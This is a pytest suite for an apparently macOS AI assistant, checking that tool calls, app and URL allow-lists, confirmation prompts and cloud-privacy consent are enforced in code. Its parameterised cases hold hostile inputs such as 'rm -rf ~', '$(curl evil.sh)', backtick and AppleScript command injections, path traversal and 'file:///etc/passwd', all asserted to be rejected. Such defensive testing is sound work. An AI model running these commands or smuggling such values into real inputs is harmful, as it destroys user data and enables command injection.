"""Tool execution and privacy policy are enforced in code, whatever the model says."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path
from typing import Any

import pytest

from setshine.config.settings import Settings, apply_patch
from setshine.core.errors import ConfigError, PolicyViolation, ToolExecutionFailed
from setshine.core.events import EventBus
from setshine.core.types import ToolCall
from setshine.observability.metrics import Metrics
from setshine.providers.registry import LLMRegistry
from setshine.security.policies import PrivacyGuard
from setshine.security.secrets import MemorySecretStore
from setshine.tools import runner
from setshine.tools.base import ConfirmationDecision, ConfirmationRequest
from setshine.tools.executor import MAX_CALLS_PER_TURN, ToolExecutor
from setshine.tools.macos.applications import AppCatalog
from tests.fakes import FakeLLM


class Recorder:
    def __init__(self) -> None:
        self.argv: list[list[str]] = []

    async def __call__(self, argv: list[str], *, timeout_s: float) -> runner.CommandResult:
        self.argv.append(list(argv))
        return runner.CommandResult(0, "", "")


@pytest.fixture
def commands(monkeypatch: pytest.MonkeyPatch) -> Recorder:
    rec = Recorder()
    for module in (
        "setshine.tools.macos.applications",
        "setshine.tools.macos.system",
        "setshine.tools.macos.controls",
    ):
        monkeypatch.setattr(f"{module}.run_command", rec)
    return rec


def executor(
    apps_dir: Path, settings: Settings | None = None, saved: list[str] | None = None
) -> tuple[ToolExecutor, list[Any]]:
    """An executor; "Always allow" choices are applied to its settings and appended to `saved`."""
    holder = [settings or Settings()]
    events: list[Any] = []
    bus = EventBus()
    bus.subscribe(lambda e: events.append(e))

    async def allow_always(key: str) -> None:
        if saved is not None:
            saved.append(key)
        current = holder[0].tools.always_allow
        holder[0] = apply_patch(holder[0], {"tools": {"always_allow": [*current, key]}})

    ex = ToolExecutor(
        settings=lambda: holder[0],
        apps=AppCatalog(search_dirs=(apps_dir,)),
        memory=None,
        audit=None,
        bus=bus,
        metrics=Metrics(),
        allow_always=allow_always,
    )
    return ex, events


class approve:  # noqa: N801 - reads as a verb at call sites
    """A confirmation callback that answers the same way every time and records the requests."""

    def __init__(self, approved: bool = True, remember: bool = False) -> None:
        self.approved, self.remember = approved, remember
        self.asked: list[ConfirmationRequest] = []

    async def __call__(self, req: ConfirmationRequest) -> ConfirmationDecision:
        self.asked.append(req)
        return ConfirmationDecision(self.approved, self.remember)


async def run(ex: ToolExecutor, name: str, args: dict, confirm=None, turn: str = "t1") -> dict:
    outcome = await ex.execute(
        ToolCall("c", name, args), turn_id=turn, confirm=confirm or approve()
    )
    return {"status": outcome.status, **json.loads(outcome.content)}


# ───────── validation and allow-lists


async def test_unknown_tools_are_refused(apps_dir: Path, commands: Recorder) -> None:
    ex, _ = executor(apps_dir)
    for name in ("run_shell", "exec", "delete_files", "osascript"):
        result = await run(ex, name, {"command": "rm -rf ~"})
        assert result["status"] == "failed"
    assert commands.argv == []


@pytest.mark.parametrize(
    "args",
    [{}, {"app": ""}, {"app": "Safari", "extra": 1}, {"app": ["Safari"]}, {"app": "x" * 200}],
)
async def test_invalid_arguments_never_reach_execution(
    apps_dir: Path, commands: Recorder, args: dict
) -> None:
    ex, _ = executor(apps_dir)
    assert (await run(ex, "open_application", args))["status"] == "failed"
    assert commands.argv == []


@pytest.mark.parametrize(
    "name",
    [
        "Safari; rm -rf ~",
        "$(curl evil.sh)",
        "../../../bin/sh",
        "Secret Tool",
        "Terminal`id`",
        "com.example.secret",
    ],
)
async def test_only_allowlisted_installed_apps_open(
    apps_dir: Path, commands: Recorder, name: str
) -> None:
    ex, _ = executor(apps_dir)
    result = await run(ex, "open_application", {"app": name})
    assert result["status"] == "failed"
    assert commands.argv == []


async def test_app_is_opened_by_bundle_id_not_model_text(
    apps_dir: Path, commands: Recorder
) -> None:
    ex, _ = executor(apps_dir)
    result = await run(ex, "open_application", {"app": "vs code"})
    assert result["status"] == "succeeded"
    assert commands.argv == [["/usr/bin/open", "-b", "com.microsoft.VSCode"]]


async def test_app_enum_offered_to_model_lists_only_allowed_apps(apps_dir: Path) -> None:
    ex, _ = executor(apps_dir)
    spec = next(s for s in ex.specs() if s.name == "open_application")
    assert set(spec.parameters["properties"]["app"]["enum"]) == {"Safari", "Visual Studio Code"}


@pytest.mark.parametrize(
    "url",
    [
        "javascript:alert(1)",
        "file:///etc/passwd",
        "data:text/html,hi",
        "http://127.0.0.1:11434/api/pull",
        "http://localhost:8080",
        "https://user:pass@example.com",
        "https://exa mple.com",
        "ftp://example.com",
        "https://example.com/\x00",
        "-a Terminal",
    ],
)
async def test_unsafe_urls_are_rejected(apps_dir: Path, commands: Recorder, url: str) -> None:
    ex, _ = executor(apps_dir)
    assert (await run(ex, "open_url", {"url": url}))["status"] == "failed"
    assert commands.argv == []


async def test_volume_is_passed_as_an_argument_never_spliced_into_script(
    apps_dir: Path, commands: Recorder
) -> None:
    ex, _ = executor(apps_dir)
    assert (await run(ex, "set_volume", {"level": 30}))["status"] == "succeeded"
    argv = commands.argv[0]
    assert argv[0] == "/usr/bin/osascript" and argv[-1] == "30"
    assert all("30" not in part for part in argv[:-1])
    assert (await run(ex, "set_volume", {"level": '30; do shell script "id"'}))[
        "status"
    ] == "failed"


async def test_runner_refuses_programs_outside_the_allowlist() -> None:
    for argv in (["/bin/sh", "-c", "id"], ["sh", "-c", "id"], ["/usr/bin/open\x00", "x"], []):
        with pytest.raises(ToolExecutionFailed):
            await runner.run_command(argv, timeout_s=1)


async def test_runner_kills_on_timeout(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(runner, "ALLOWED_PROGRAMS", frozenset({"/bin/sleep"}))
    from setshine.core.errors import ToolTimeout

    with pytest.raises(ToolTimeout):
        await runner.run_command(["/bin/sleep", "5"], timeout_s=0.2)


# ───────── policy, confirmation and lifecycle


async def test_disabled_tools_are_denied_even_if_the_model_asks(
    apps_dir: Path, commands: Recorder
) -> None:
    s = apply_patch(Settings(), {"tools": {"enabled": {"open_application": False}}})
    ex, _ = executor(apps_dir, s)
    assert "open_application" not in [t.name for t in ex.specs()]
    assert (await run(ex, "open_application", {"app": "Safari"}))["status"] == "failed"
    assert commands.argv == []


async def test_opening_a_site_asks_first_and_decline_stops_it(
    apps_dir: Path, commands: Recorder
) -> None:
    ex, _ = executor(apps_dir)
    confirm = approve(False)
    result = await run(ex, "open_url", {"url": "https://example.com"}, confirm)
    req = confirm.asked[0]
    assert result["status"] == "declined" and not req.sensitive
    assert req.target == "example.com" and req.can_remember and req.remember_label == "example.com"
    assert commands.argv == []
    ok = approve(True)
    assert (await run(ex, "open_url", {"url": "https://example.com"}, ok, turn="t2"))[
        "status"
    ] == "succeeded"
    assert commands.argv == [["/usr/bin/open", "https://example.com"]]


async def test_always_allow_a_site_stops_asking_for_it_and_its_subdomains(
    apps_dir: Path, commands: Recorder
) -> None:
    saved: list[str] = []
    ex, _ = executor(apps_dir, saved=saved)
    first = approve(True, remember=True)
    await run(ex, "open_url", {"url": "https://www.example.com/a"}, first)
    assert saved == ["web:example.com"]  # "www." isn't part of the site
    later = approve(True)
    for i, url in enumerate(("https://example.com/b", "https://docs.example.com/")):
        assert (await run(ex, "open_url", {"url": url}, later, turn=f"t{i + 2}"))[
            "status"
        ] == "succeeded"
    assert later.asked == []
    await run(ex, "open_url", {"url": "https://notexample.com/"}, later, turn="t9")
    assert len(later.asked) == 1  # a lookalike domain still asks


async def test_always_allow_an_app_stops_asking_for_that_app_only(
    apps_dir: Path, commands: Recorder
) -> None:
    saved: list[str] = []
    ex, _ = executor(apps_dir, saved=saved)
    await run(ex, "open_application", {"app": "Safari"}, approve(True, remember=True))
    assert saved == ["app:com.apple.Safari"]
    later = approve(True)
    await run(ex, "open_application", {"app": "Safari"}, later, turn="t2")
    assert later.asked == []
    await run(ex, "open_application", {"app": "Visual Studio Code"}, later, turn="t3")
    assert [r.target for r in later.asked] == ["Visual Studio Code"]


async def test_no_remember_unless_the_user_chooses_it(apps_dir: Path, commands: Recorder) -> None:
    saved: list[str] = []
    ex, _ = executor(apps_dir, saved=saved)
    await run(ex, "open_application", {"app": "Safari"}, approve(True))
    again = approve(True)
    await run(ex, "open_application", {"app": "Safari"}, again, turn="t2")
    assert saved == [] and len(again.asked) == 1


async def test_sensitive_actions_always_ask_and_can_never_be_remembered(
    apps_dir: Path, commands: Recorder, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def wifi_device() -> str:
        return "en0"

    monkeypatch.setattr("setshine.tools.macos.controls._wifi_device", wifi_device)
    saved: list[str] = []
    ex, _ = executor(apps_dir, saved=saved)
    for turn in ("t1", "t2"):
        confirm = approve(True, remember=True)  # even if a UI sent "remember"
        assert (await run(ex, "set_wifi", {"on": False}, confirm, turn=turn))[
            "status"
        ] == "succeeded"
        assert confirm.asked[0].sensitive and not confirm.asked[0].can_remember
    assert saved == []
    assert commands.argv == [["/usr/sbin/networksetup", "-setairportpower", "en0", "off"]] * 2


def test_always_allow_entries_are_validated() -> None:
    ok = apply_patch(
        Settings(), {"tools": {"always_allow": ["web:b.com", "app:com.x", "web:b.com"]}}
    )
    assert ok.tools.always_allow == ["app:com.x", "web:b.com"]
    for bad in ("shell:rm", "web:", "web:a b.com", "app:x;y", "web:" + "a" * 300):
        with pytest.raises(ConfigError):
            apply_patch(Settings(), {"tools": {"always_allow": [bad]}})


async def test_trusted_domains_skip_confirmation(apps_dir: Path, commands: Recorder) -> None:
    s = apply_patch(
        Settings(),
        {
            "tools": {
                "allowed_url_domains": ["python.org"],
                "confirmation": {"open_url": "sensitive"},
            }
        },
    )
    ex, _ = executor(apps_dir, s)
    confirm = approve(True)
    assert (await run(ex, "open_url", {"url": "https://docs.python.org/3/"}, confirm))[
        "status"
    ] == "succeeded"
    assert confirm.asked == []


async def test_confirmation_timeout_counts_as_declined(apps_dir: Path, commands: Recorder) -> None:
    ex, _ = executor(apps_dir)
    ex._confirm_timeout = 0.05

    async def never(req: ConfirmationRequest) -> ConfirmationDecision:
        await asyncio.sleep(10)
        return ConfirmationDecision(True)

    assert (await run(ex, "open_url", {"url": "https://example.com"}, never))[
        "status"
    ] == "declined"
    assert commands.argv == []


async def test_repeated_identical_calls_execute_once_per_turn(
    apps_dir: Path, commands: Recorder
) -> None:
    ex, _ = executor(apps_dir)
    for _ in range(3):
        assert (await run(ex, "open_application", {"app": "Safari"}))["status"] == "succeeded"
    assert len(commands.argv) == 1


async def test_calls_per_turn_are_capped(apps_dir: Path, commands: Recorder) -> None:
    ex, _ = executor(apps_dir)
    results = [await run(ex, "set_volume", {"level": i}) for i in range(MAX_CALLS_PER_TURN + 2)]
    assert results[-1]["status"] == "failed" and len(commands.argv) == MAX_CALLS_PER_TURN


async def test_a_hung_tool_times_out_without_wedging(
    apps_dir: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def hang(argv: list[str], *, timeout_s: float) -> runner.CommandResult:
        await asyncio.sleep(60)
        raise AssertionError

    monkeypatch.setattr("setshine.tools.macos.system.run_command", hang)
    ex, _ = executor(apps_dir)
    ex.tools["set_volume"].timeout_s = 0.05  # type: ignore[misc]
    result = await asyncio.wait_for(run(ex, "set_volume", {"level": 10}), 3)
    assert result["status"] == "failed"


async def test_tool_activity_never_includes_url_paths(apps_dir: Path, commands: Recorder) -> None:
    ex, events = executor(apps_dir)
    await run(ex, "open_url", {"url": "https://example.com/private?token=abc"}, approve(True))
    payloads = json.dumps([e.payload for e in events])
    assert "token=abc" not in payloads and "example.com" in payloads


# ───────── privacy policy at the service layer


def registry(settings: Settings) -> LLMRegistry:
    holder = [settings]
    secrets = MemorySecretStore({"anthropic": "sk-ant-test-abcdef123456"})
    fake = FakeLLM(location="cloud")
    reg = LLMRegistry(
        lambda: holder[0],
        secrets,
        PrivacyGuard(lambda: holder[0]),
        factories={"anthropic": lambda s, k: fake},
    )
    reg._holder = holder  # type: ignore[attr-defined]
    return reg


async def test_local_only_blocks_cloud_providers_in_the_service_layer() -> None:
    reg = registry(Settings())
    with pytest.raises(PolicyViolation):
        reg.get("anthropic")


async def test_cloud_requires_explicit_per_provider_consent() -> None:
    reg = registry(apply_patch(Settings(), {"privacy": {"local_only": False}}))
    with pytest.raises(PolicyViolation):
        reg.get("anthropic")


async def test_a_held_cloud_provider_rechecks_policy_on_every_request() -> None:
    s = apply_patch(
        Settings(), {"privacy": {"local_only": False, "cloud_consent": {"anthropic": True}}}
    )
    reg = registry(s)
    provider = reg.get("anthropic")  # allowed now
    reg._holder[0] = apply_patch(s, {"privacy": {"local_only": True}})  # type: ignore[attr-defined]
    from setshine.core.types import ChatMessage, GenerationRequest

    with pytest.raises(PolicyViolation):
        async for _ in provider.stream(GenerationRequest("m", (ChatMessage("user", "hi"),))):
            pass


def test_cloud_fallback_needs_consent() -> None:
    s = apply_patch(
        Settings(), {"llm": {"fallback_enabled": True, "fallback_order": ["anthropic"]}}
    )
    assert registry(s).fallbacks() == []
    s = apply_patch(s, {"privacy": {"local_only": False, "cloud_consent": {"anthropic": True}}})
    assert registry(s).fallbacks() == ["anthropic"]


async def test_cloud_voice_is_blocked_in_local_only_mode() -> None:
    from setshine.providers.tts.commercial import OpenAISpeech

    s = Settings()
    tts = OpenAISpeech(
        MemorySecretStore({"openai": "sk-test-abcdefghijklmnop"}), PrivacyGuard(lambda: s)
    )
    with pytest.raises(PolicyViolation):
        await tts.synthesize("hello", voice="alloy")
